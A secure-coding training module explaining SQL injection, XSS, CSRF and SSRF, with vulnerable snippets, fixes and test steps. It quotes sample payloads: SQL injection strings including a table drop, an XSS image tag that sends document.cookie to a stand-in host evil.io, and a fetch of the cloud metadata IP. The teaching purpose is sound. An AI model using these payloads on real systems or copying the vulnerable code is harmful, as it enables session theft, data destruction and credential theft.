# 05 - The Web Vulnerability Family

> XSS, SQL injection, CSRF, SSRF - four names, one underlying disease: **data crossing a
> trust boundary and getting interpreted as something more powerful than data.** This
> module builds that unifying intuition, then walks each member with a minimal example.
> The prescriptive rules live in [api-web-security](../standards/api-web-security.md)
> and [database-security](../standards/database-security.md).

## The unifying idea: injection is a confusion of channels

Computers constantly mix **code and data in one string**: an SQL query is instructions
*and* values; an HTML page is markup *and* content; a URL is protocol *and* parameters.
Injection happens when attacker-controlled data is concatenated into such a string and
the interpreter downstream - database, browser, shell - can't tell where your
instructions end and the attacker's data begins… so it executes the data.

The universal cure follows directly: **keep the channels separate** - pass data through
mechanisms that are *structurally incapable* of promoting it to code (parameterized
queries, auto-escaping templates), rather than trying to sanitize the code-like bits
out of it (blocklists lose; attackers know more encodings than you).

## SQL injection - code in the query channel

```python
# The bug - attacker's input becomes SQL grammar
cursor.execute(f"SELECT * FROM users WHERE email = '{email}'")
# email = "' OR '1'='1"        → returns every user
# email = "'; DROP TABLE users;--"  → goodbye
```

**Why it matters:** direct line to the crown jewels - read every row (breach), modify
rows (fraud), sometimes execute OS commands. Twenty-five years old and still breaching
companies, because one f-string anywhere suffices.

**Protection:** parameterization - `execute("... WHERE email = %s", (email,))` - sends
query *structure* and *values* separately; the value can contain any characters and
remains, structurally, a value. ORMs do this by default; the residual risk is the raw
escape hatches ([database-security](../standards/database-security.md) lists them per
library). Defense in depth: a DB role that couldn't `DROP TABLE` even if injection
landed. **Verify:** injection-string tests + grep-audit for interpolation near queries.
**If it fails:** [database-exposure playbook](../incident-response/playbooks/database-exposure.md) -
and note the same confusion generalizes: NoSQL operator injection, shell command
injection (`os.system("convert " + filename)`), LLM prompts ([module 8](08-ai-security.md)).

## XSS - code in the HTML channel

```jsx
// The bug - user bio rendered as raw HTML
<div dangerouslySetInnerHTML={{ __html: user.bio }} />
// bio = <img src=x onerror="fetch('https://evil.io/?c='+document.cookie)">
```

**What it is:** Cross-Site Scripting - attacker's JavaScript executing in *another
user's* browser, on *your* origin. That origin context is the whole point: the script
can read what that user's page can read and do what that user can do - session
(mitigated by `HttpOnly`), DOM contents, authenticated fetches to your API. *Stored*
XSS (payload saved, served to everyone) is the worst; *reflected* (payload in a crafted
link) needs per-victim delivery.

**Why it matters:** it turns one text field into account takeover at scale - and every
user-content feature (comments, names!, filenames, support messages rendered in your
admin panel) is surface.

**Protection:** frameworks auto-escape by default - `{user.bio}` in React/Jinja renders
`<img>` as harmless text. So modern XSS enters through the *bypasses*:
`dangerouslySetInnerHTML`, `v-html`, `|safe` (each a review flag), plus URL contexts
(`href={userUrl}` with `javascript:alert(1)`) and rich-text features (sanitize with
DOMPurify/nh3 at render time). Backstops: CSP (forbids inline/unknown scripts - turns
"XSS" into "nothing happened"), `HttpOnly` cookies. **Verify:** the probe sweep -
`<img src=x onerror=alert(1)>` into every field, visit every rendering surface
([security-review checklist](../checklists/security-review.md)). **If it fails:**
scope like [unauthorized-access](../incident-response/playbooks/unauthorized-access.md)
(the script acted *as* users) + session revocation.

## CSRF - riding the cookie channel

**What it is:** Cross-Site Request Forgery exploits cookies being attached
*automatically*: a page on `evil.com` submits a hidden form to
`yourapp.com/settings/email` - the victim's browser dutifully includes their session
cookie, and your server sees an authenticated request the *user never intended*. The
attacker never sees the cookie; they don't need to - they're spending it, not stealing
it.

**Why it matters:** any state-changing endpoint (change email → then "forgot password"
→ takeover) is callable by any site your user visits, absent defenses.

**Protection:** prove the request originated from *your* pages: `SameSite` cookies
(browser won't attach the cookie cross-site - the modern first line) plus CSRF tokens
(a secret embedded in your forms that `evil.com` can't read, thanks to the same-origin
policy) for high-impact actions; never mutate on GET. Token-in-header APIs (no cookies)
are structurally immune - the header isn't auto-attached. **Verify:** replay a
state-change from a foreign origin; assert rejection. **Failure** looks like
unauthorized account changes with "legitimate" session logs - squint for referer/origin
anomalies.

## SSRF - forging requests from the inside

```ts
// The bug - "add image by URL" feature
const img = await fetch(req.body.imageUrl);   // attacker: http://169.254.169.254/…
```

**What it is:** Server-Side Request Forgery - the attacker makes *your server* perform
a request they compose. Your server sits somewhere privileged: inside the VPC (reaching
the database, admin dashboards, internal APIs that "don't need auth, they're
internal") and next to the **cloud metadata endpoint** (`169.254.169.254`), which
hands out the instance's cloud credentials - the Capital One breach in one URL.

**Why it matters:** it converts an internet-facing convenience feature into an internal
network scanner and credential harvester, defeating every "it's not exposed" assumption
([module 7](07-cloud-and-infrastructure.md)).

**Protection:** treat every server-side fetch of user-influenced URLs as hostile:
scheme/host allowlists, resolve-then-reject private IP ranges, no redirect-following
(redirects launder forbidden targets), egress-isolated fetcher where possible, IMDSv2.
Full recipe in [api-web-security](../standards/api-web-security.md); hidden surfaces -
PDF renderers, image proxies, webhook testers, **LLM browsing tools** - are where it
actually ships. **Verify:** point every URL-accepting feature at the metadata IP and an
internal hostname; assert refusal pre-request. **If it fails:** assume internal-network
exposure - [server-compromise](../incident-response/playbooks/server-compromise.md)
scoping mindset.

## The family resemblance, summarized

| | Interpreter confused | Attacker's data becomes | Structural fix |
|---|---|---|---|
| SQLi | Database | Query grammar | Parameterization |
| XSS | Victim's browser | Script on your origin | Auto-escaping + sanitizer |
| CSRF | Your server (via browser's cookie reflex) | An authenticated intent | SameSite + origin-bound tokens |
| SSRF | Your server's HTTP client | A privileged network position | URL allowlists + egress isolation |

Same lesson four times: **don't launder untrusted data into a more privileged
interpretation** - and prefer defenses that make the promotion impossible over
defenses that try to spot evil input. When you meet a new technology (GraphQL,
WebSockets, LLM tools), ask the family's question first: *what interpreters receive
user data here, and what separates instructions from data?* You'll usually predict its
vulnerability class before reading about it.

## Further reading

- PortSwigger Web Security Academy - free labs for all four; do SQLi and XSS at minimum - https://portswigger.net/web-security
- OWASP Cheat Sheets (per-vulnerability, cited in the standards) - https://cheatsheetseries.owasp.org/
- OWASP Juice Shop - a deliberately vulnerable app to practice on locally - https://owasp.org/www-project-juice-shop/
